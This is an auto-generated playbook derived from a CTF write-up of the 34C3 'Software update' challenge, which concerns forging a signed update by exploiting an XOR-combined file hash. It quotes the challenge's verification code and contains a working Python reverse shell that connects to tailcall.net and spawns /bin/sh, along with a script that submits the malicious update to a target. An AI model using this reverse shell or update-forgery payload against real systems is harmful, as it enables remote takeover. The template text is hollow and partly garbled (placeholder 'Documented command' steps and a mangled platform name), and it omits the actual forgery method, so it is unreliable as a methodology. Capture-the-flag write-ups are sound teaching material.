# Software update (Crypto, 182p, 23 solved)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2D1116B508BFFE18`
> Repository: p4-team/ctf
> Original path: 2017-12-29-34c3/crypto_software_update/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2017-12-29-34c3/crypto_software_update/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** 2017 12 29 34 C 3
**Difficulty:** 

## Description

Public 2017 12 29 34 c 3 write-up for Software update (Crypto, 182p, 23 solved).

## Concept

Public 2017 12 29 34 c 3 write-up for Software update (Crypto, 182p, 23 solved).

## Objective

Reproduce the documented solution for Software update (Crypto, 182p, 23 solved) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

netcat, python, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```python
def check_signature(path, public_key):
    
    hash_value = compute_hash(path + "/signed_data")
    with open(path + "/" + signature_filename, "rb") as f:
        signature = f.read()
    verifier = PKCS1_PSS.new(public_key)
    return verifier.verify(Crypto.Hash.SHA256.new(hash_value), signature)
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```python
def compute_hash(directory):
    """compute a hash of all files contained in ."""
    
    files = glob.glob(directory + "/**", recursive=True)
    files.sort()
    files.remove(directory + "/")
    result = bytearray(hashlib.sha256().digest_size)
    
    for filename in files:
        complete_path = filename
        relative_path = os.path.relpath(filename, directory)
        if os.path.isfile(complete_path):
            with open(complete_path, "rb") as f:
                h = hashlib.sha256(relative_path.encode('ASCII'))
                h.update(b"\0")
                h.update(f.read())
        elif os.path.isdir(complete_path):
            relative_path += "/"
            h = hashlib.sha256(relative_path.encode('ASCII') + b"\0")
        else:
            pass
        
        result = xor(result, h.digest())
    
    return result
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```python
import socket,subprocess,os
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("tailcall.net",12345))
os.dup2(s.fileno(),0)
os.dup2(s.fileno(),1)
os.dup2(s.fileno(),2)
p=subprocess.call(["/bin/sh","-i"])
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```python
def send_payload():
    with codecs.open("new_update/sw_update.zip", "rb") as input_file:
        payload = base64.b64encode(input_file.read())
        s = nc("{target_ip}", 2023)
        msg = s.recv(9999)
        challenge = re.findall(b"Proof of work challenge: (.*)\s+", msg)[0]
        send(s, str(solve_proof_of_work(challenge)))
        print(s.recv(9999))
        send(s, payload)
        print(s.recv(9999))
send_payload()
```

## Source

- Repository: `p4-team/ctf`
- Path: `2017-12-29-34c3/crypto_software_update/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2017-12-29-34c3/crypto_software_update/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
